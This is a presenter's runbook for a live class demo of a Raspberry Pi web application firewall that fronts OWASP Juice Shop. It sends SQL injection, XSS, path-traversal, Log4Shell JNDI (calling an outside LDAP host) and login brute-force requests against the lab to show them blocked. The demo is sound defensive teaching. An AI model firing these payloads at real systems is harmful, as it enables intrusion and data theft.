# Class Demo: How the WAF Works

A 12–15 minute live walkthrough. Each step lists **what to run**, **what the class should see**, and **what to say**.

- **Pi (WAF gateway):** `192.168.50.1` (Wi-Fi AP `WAF-Lab-Net`), wired `10.0.0.1`
- **Backend laptop (OWASP Juice Shop + Origin Guard):** `10.0.0.2:3000`, wired only
- **Presenter laptop (Windows):** joined to `WAF-Lab-Net`, e.g. `192.168.50.146`
- **SOC dashboard:** `http://localhost:8443` through an SSH tunnel. It isn't published on the hotspot, so classmates can't ban you or switch off the WAF.

> In Windows PowerShell, `curl` is an alias for `Invoke-WebRequest`. Type **`curl.exe`** for every command below.

---

## Part A — Before class (do this the night before and again 15 minutes before)

### A1. Get the fixed code onto the Pi
```bash
ssh pi5@192.168.50.1
cd ~/Web-App-Firewall-Project
git stash            # parks the hand-edited rule files from earlier debugging
git pull
```

### A2. Exempt your presenter laptop from bans
Find your laptop's hotspot IP (`ipconfig` → Wi-Fi IPv4). Then on the Pi:
```bash
grep -q '^UBA_EXEMPT_IPS=' .env || echo 'UBA_EXEMPT_IPS=' >> .env
sed -i 's/^UBA_EXEMPT_IPS=.*/UBA_EXEMPT_IPS=192.168.50.146/' .env   # your IP here
```
Without this, the canary and UBA demos **kernel-drop your own laptop**, which cuts your SSH session ("client_loop: send disconnect: Connection reset") and makes the WAF look offline. Your laptop can still get the Proof-of-Work challenge, which you just solve in the browser.

### A3. Deploy and reset to a clean state
```bash
cd waf && ./setup.sh
cd .. && ./scripts/reset-demo.sh
```
`reset-demo.sh` restores the seed IP lists, flushes the kernel blackhole, recreates the WAF, and prints the WAF logs if it fails to start. **Run it before every rehearsal and right before class.**

### A4. Pre-flight check (Pi)
```bash
cd ~/Web-App-Firewall-Project/waf
docker compose ps                       # all 3 containers "Up", none "Restarting"
curl -k -s -o /dev/null -w "home %{http_code}\n" https://192.168.50.1/                    # 200
curl -k -s -o /dev/null -w "admin %{http_code}\n" https://192.168.50.1/administration     # 403
curl -k --cert certs/client.crt --key certs/client.key -s -o /dev/null \
     -w "admin+cert %{http_code}\n" https://192.168.50.1/administration                    # 200
```
If `home` is `502`, the WAF is up but the backend laptop isn't. Start Juice Shop on it (`cd backend && docker compose up -d`) and check the cable.

### A5. Pin the laptop to WAF-Lab-Net and copy the client certificate
WAF-Lab-Net has no internet, so Windows keeps switching back to your home Wi-Fi, which kills SSH sessions and the tunnel. `setup.sh` also issues a new client certificate on every run. This script takes care of both. Run it from this repo in PowerShell, using your home Wi-Fi's profile name:
```powershell
.\scripts\laptop-demo-prep.ps1 -HomeWifi "Verizon_3L337"
```
What it does:
- Sets your home Wi-Fi to manual connect and joins WAF-Lab-Net.
- Copies `client.crt`, `client.key` and `rootCA.crt` into `C:\Users\joell\waf-lab\waf\certs`, with one password prompt.
- Checks the files match and builds `client.p12` (password `wafclass`). Windows `curl.exe` can only use a `.p12` for client certificates.
- Tests `/administration` with the certificate. It should print `HTTP 200`.

After class, run it again with `-Restore` to go back to your home Wi-Fi.

Also copy the updated `scripts/purple-team-suite.py` from this repo to `C:\Users\joell\waf-lab\scripts\`.

### A6. Open the SOC tunnel and get the admin token
The dashboard only listens on the Pi's loopback. In a PowerShell window you keep open for the whole demo:
```powershell
ssh -L 8443:localhost:8443 pi5@192.168.50.1
```
In that SSH session, print the admin token. The dashboard asks for it the first time you click an attack, ban or mode button:
```bash
grep SOC_ADMIN_TOKEN ~/Web-App-Firewall-Project/.env
```
Paste it once per browser tab. Don't show it on the projector.

### A7. Open these before you start
1. Browser tab: `http://localhost:8443` (SOC dashboard, through the tunnel)
2. Browser tab: `https://192.168.50.1/` (Juice Shop through the WAF; accept the self-signed cert)
3. PowerShell in `C:\Users\joell\waf-lab`
4. SSH session to the Pi in `~/Web-App-Firewall-Project/waf`

---

## Part B — The demo

### 1. The big picture (1 min)
Show the architecture diagram from the README.
**Say:** "Every request from the Wi-Fi network hits the Raspberry Pi first. Nginx terminates TLS and ModSecurity inspects the request against the OWASP Core Rule Set. Only clean requests are forwarded over a private cable to the real app. The app server rejects anything that didn't come through the WAF."

### 2. Normal traffic passes (30 s)
Browse Juice Shop at `https://192.168.50.1/` and search for `apple`.
```powershell
curl.exe -k -s -o NUL -w "%{http_code}`n" "https://192.168.50.1/rest/products/search?q=apple"
```
**Expect:** `200`. **Say:** "A WAF that blocks real users is useless. Legitimate traffic goes straight through."

### 3. SQL injection is blocked (1 min)
```powershell
curl.exe -k -s -o NUL -w "%{http_code}`n" "https://192.168.50.1/rest/products/search?q=%27%20OR%201=1--"
```
**Expect:** `403`, and a new red event in the dashboard's live stream (CRS SQLi rule, MITRE `T1190`).
**Say:** "ModSecurity doesn't match one exact string. Each suspicious pattern adds to an *anomaly score*, and once the score reaches 5 the request is blocked. We run Paranoia Level 2."

### 4. XSS, path traversal and Log4Shell (1 min)
```powershell
curl.exe -k -s -o NUL -w "XSS %{http_code}`n"  "https://192.168.50.1/rest/products/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
curl.exe -k -s -o NUL -w "LFI %{http_code}`n"  "https://192.168.50.1/ftp?file=../../../../etc/passwd"
curl.exe -k -s -o NUL -w "JNDI %{http_code}`n" -H 'X-Api-Version: ${jndi:ldap://198.51.100.1/x}' https://192.168.50.1/
```
**Expect:** three `403`s. **Say:** "These are different attack classes from the OWASP Top 10, all caught by the same rule engine."

### 5. Detection-only vs. blocking mode (1 min, optional)
Click **MODE: BLOCKING** in the dashboard to switch to detection-only, then re-run the SQLi command from step 3.
**Expect:** the request now gets through (not `403`), but the event is still logged. Switch back to BLOCKING.
**Say:** "Real teams deploy new rules in detection-only mode first, so they can tune out false positives before blocking."
*Rehearse this step. If the toggle doesn't change the result, skip it.*

### 6. Zero-trust admin area with mutual TLS (1 min)
```powershell
curl.exe -k -s -o NUL -w "no cert %{http_code}`n" https://192.168.50.1/administration
curl.exe -k --cert-type P12 --cert "waf\certs\client.p12:wafclass" -s -o NUL -w "with cert %{http_code}`n" https://192.168.50.1/administration
```
(Run from `C:\Users\joell\waf-lab`. Windows `curl.exe` needs the `.p12`; it can't load `client.crt` + `client.key`.)
**Expect:** `403`, then `200`. **Say:** "Passwords can be phished. Here the *device* must prove its identity with a certificate signed by our own CA during the TLS handshake. Spoofing the verification header is blocked too (rule 20002)."

### 7. Login brute force gets throttled (1 min)
```powershell
1..10 | % { curl.exe -k -s -o NUL -w "try $_ -> %{http_code}`n" -X POST -H "Content-Type: application/json" -d '{\"email\":\"admin@juice-sh.op\",\"password\":\"guess\"}' https://192.168.50.1/rest/user/login }
```
**Expect:** `401` for the first attempts, then `429 Too Many Requests` (rule 20003, more than 5 attempts per minute).
**Say:** "The WAF keeps per-IP state, so it can spot behaviour across many requests, not just inside a single request."

### 8. Deception: honeypot + canary token (2 min, the highlight)
Step 1, the attacker looks for secrets:
```powershell
curl.exe -k https://192.168.50.1/.env
```
**Expect:** a ~1.5 s pause (tarpit), then a realistic `.env` with `AWS_ACCESS_KEY_ID=AKIA_CANARY_...`. The dashboard logs a honeypot trap.
**Say:** "`/.env` doesn't exist on the real app. The WAF quietly routed the attacker to a honeypot, which handed out a fake key that we generated and are now watching for."

Step 2, the attacker uses the stolen key. Wait ~5 seconds, then paste the key in:
```powershell
curl.exe -k -s -o NUL -w "%{http_code}`n" -H "Authorization: Bearer AKIA_CANARY_xxxxxxxxxxxx" https://192.168.50.1/rest/user/whoami
```
**Expect:** `403` (rule 20006 canary tripwire) and a CRITICAL event in the dashboard.
**Say:** "Nobody legitimate has this key, so this is a guaranteed true positive. A normal attacker IP is escalated straight to a kernel-level drop. My laptop is on the exempt list so I don't lock myself out."
*After this step your laptop is PoW-gated. Browser pages show the challenge (solve it), and curl gets `302`. That's expected and sets up step 9.*

To show the kernel drop for real, click **🍯 Honeypot Canary** in the dashboard's Attack Launcher (the attack comes from the SOC container), then on the Pi:
```bash
sudo nft list set inet waf_defense blackhole_ipv4
```

### 9. Behaviour analytics (UBA) and the Proof-of-Work gate (2 min)
In the dashboard Attack Launcher, click **🤖 Robotic Cadence** and **🔍 Sequential IDOR**. Point at the UBA table: risk score, tags (`Robotic-Cadence`, `Sequential-IDOR`) and tier.
**Say:** "Bots don't type like people. Ten requests with almost zero timing jitter, or walking user IDs 1, 2, 3, 4, raises a risk score. 45 points means a Proof-of-Work challenge, 80 an L7 ban, 95 a kernel drop."

Then open `https://192.168.50.1/__waf_challenge` in the browser.
**Say:** "Suspicious clients must make the browser burn CPU solving a SHA-256 puzzle before they get a clearance cookie. That costs a real person almost nothing, but it's very expensive for a bot sending thousands of requests."

### 10. Nobody can go around the WAF (1 min)
On the Pi (the only machine wired to the backend):
```bash
curl -s -o /dev/null -w "direct to origin: %{http_code}\n" http://10.0.0.2:3000/
```
**Expect:** `403`. **Say:** "The app only accepts requests carrying a secret header that only the WAF adds, and the backend firewall only accepts the Pi. Skipping the WAF gets you nothing."

### 11. Automated purple-team run (1–2 min, finale)
First run `./scripts/reset-demo.sh` in the Pi SSH session. Steps 8–9 left your laptop PoW-gated, which would turn the suite's `403`s into `302`s. The SOC tunnel stays up. If the dashboard stalls, refresh it once the SOC console has restarted.
```powershell
cd C:\Users\joell\waf-lab
python scripts\purple-team-suite.py
```
**Expect:** 20 scenarios with PASS/FAIL and a report in `reports\waf-uba-forensic-report.md`.
**Say:** "Defence has to be tested continuously. This suite replays all the attacks and grades the WAF."
*Run it **once** per reset. After the IDOR scenario, your laptop sits in the PoW list, so a second run gets `302` redirects instead of `403`s. Run `./scripts/reset-demo.sh` on the Pi between runs.*

---

## Part C — If something breaks mid-demo

| Symptom | Cause | Fix (on the Pi) |
| :--- | :--- | :--- |
| All requests return `000` / suite says "unreachable" | WAF container is crash-looping, or your IP is kernel-dropped | `docker compose ps`, then `docker logs --tail 30 perimeter-waf`, then `../scripts/reset-demo.sh` |
| SSH drops with "Connection reset" | Your laptop got kernel-dropped | From another device or the Pi console: `sudo nft flush set inet waf_defense blackhole_ipv4`, and add your IP to `UBA_EXEMPT_IPS` |
| Every page redirects to `/__waf_challenge` | Your IP is PoW-gated | Solve it in the browser, or run `reset-demo.sh` |
| Homepage `502` | Backend laptop / Juice Shop is down | On the backend: `cd backend && docker compose up -d`, then check the cable |
| `403` on everything | Your IP got L7-banned, or the 404-velocity rule fired (more than 10 404s/min) | Wait 60 s, or run `reset-demo.sh` |
| Dashboard buttons say "token rejected" / 503 | Wrong token, or `SOC_ADMIN_TOKEN` missing from `.env` | `grep SOC_ADMIN_TOKEN .env`. If it's empty, re-run `waf/setup.sh` |
| `http://localhost:8443` won't load | SSH tunnel closed | Re-run `ssh -L 8443:localhost:8443 pi5@192.168.50.1` |

Quick health check: `docker exec perimeter-waf nginx -t`
